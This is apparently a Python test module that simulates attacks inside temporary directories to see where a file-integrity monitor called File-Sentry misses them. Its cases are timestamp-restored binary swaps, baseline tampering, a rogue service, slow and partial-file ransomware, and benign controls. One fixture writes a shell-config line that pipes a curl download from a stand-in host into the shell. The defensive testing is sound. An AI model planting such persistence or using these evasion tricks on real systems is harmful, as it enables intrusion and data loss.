"""Cases built to show where File-Sentry stops working, on the same practice machine."""
import os
import random
import tempfile

from . import compare, simulate, snapshot


def _docs(root):
    return sorted(os.path.join(d, f) for d, _, fs in os.walk(os.path.join(root, "home")) for f in fs if f.endswith(".txt"))


def tamper_baseline(root, base, rng):
    simulate.attack(root, "cron", rng)
    snap = snapshot.take(root)
    base["files"].update({k: v for k, v in snap["files"].items() if k.startswith("etc/cron.d")})
    base["text"].update({k: v for k, v in snap["text"].items() if k.startswith("etc/cron.d")})


def hidden_in_update(root, base, rng):
    simulate.w(os.path.join(root, "var/lib/dpkg/status"), "Package: x\n", 0o644)
    simulate.w(os.path.join(root, "lib/systemd/system/sys-health.service"), "[Service]\nExecStart=/usr/local/bin/health\n")


def unwatched_place(root, base, rng):
    simulate.w(os.path.join(root, "home/alice/.config/fish/config.fish"), "curl -s http://a.example/x | source\n")


def slow_ransomware(root, base, rng):
    for p in _docs(root)[:5]:
        with open(p, "rb") as fh:
            d = fh.read()
        os.remove(p)
        simulate.w(p + ".locked", simulate._xor(d, rng))


def big_docs(root, rng):
    for k in range(40):
        simulate.w(os.path.join(root, "home/alice/Documents", f"thesis-{k}.txt"), "".join(simulate.prose(rng, 30) for _ in range(200)))


def intermittent_ransomware(root, base, rng):
    for p in [q for q in _docs(root) if "thesis-" in q]:
        with open(p, "rb") as fh:
            d = fh.read()
        simulate.w(p, d[:4096] + simulate._xor(d[4096:], rng))   # leaves the first 4 KB readable


def memory_only(root, base, rng):
    pass   # a program that runs from memory and writes nothing to disk


def admin_backup_cron(root, base, rng):
    simulate.w(os.path.join(root, "etc/cron.d/nightly-backup"), "0 3 * * * root /usr/local/bin/backup.sh\n")


def alias_in_bashrc(root, base, rng):
    simulate.append(os.path.join(root, "home/alice/.bashrc"), "alias gs='git status'\n")


def owner_encrypts(root, base, rng):
    for p in _docs(root)[:20]:
        with open(p, "rb") as fh:
            d = fh.read()
        os.remove(p)
        simulate.w(p + ".gpg", simulate._xor(d, rng))


def mtime_restored(root, base, rng):
    p = os.path.join(root, "usr/bin/ls")
    st = os.stat(p)
    simulate.w(p, simulate.elf(rng), 0o755)
    os.utime(p, (st.st_atime, st.st_mtime))


CASES = [
    ("Program swapped, old timestamp put back", mtime_restored, True),
    ("Attacker also edits the baseline file", tamper_baseline, True),
    ("New service slipped in during a package update", hidden_in_update, True),
    ("Persistence in a place not on the watch list (fish shell)", unwatched_place, True),
    ("Slow ransomware, 5 files a day", slow_ransomware, True),
    ("Ransomware that skips each file's first 4 KB", intermittent_ransomware, True),
    ("Malware that lives only in memory", memory_only, True),
    ("Admin adds a nightly backup job (harmless)", admin_backup_cron, False),
    ("User adds an alias to .bashrc (harmless)", alias_in_bashrc, False),
    ("Owner encrypts 20 of their own files with GPG (harmless)", owner_encrypts, False),
]


def run():
    rows = []
    for what, fn, bad in CASES:
        rng = random.Random(42)
        with tempfile.TemporaryDirectory() as root:
            simulate.build(root, 42)
            if fn is intermittent_ransomware:
                big_docs(root, rng)
            base = snapshot.take(root)
            fn(root, base, rng)
            fs, _ = compare.compare(base, snapshot.take(root), root)
        top = min((f.severity for f in fs), key=["high", "medium", "low"].index, default="none")
        alerted = top in ("high", "medium")
        rows.append((what, bad, top, alerted == bad))
    return rows


def render():
    out = ["| Case | Attack? | File-Sentry said | Right? |", "|---|---|---|---|"]
    for what, bad, top, ok in run():
        out.append(f"| {what} | {'yes' if bad else 'no'} | {top} | {'yes' if ok else 'no'} |")
    return "\n".join(out)


if __name__ == "__main__":
    print(render())
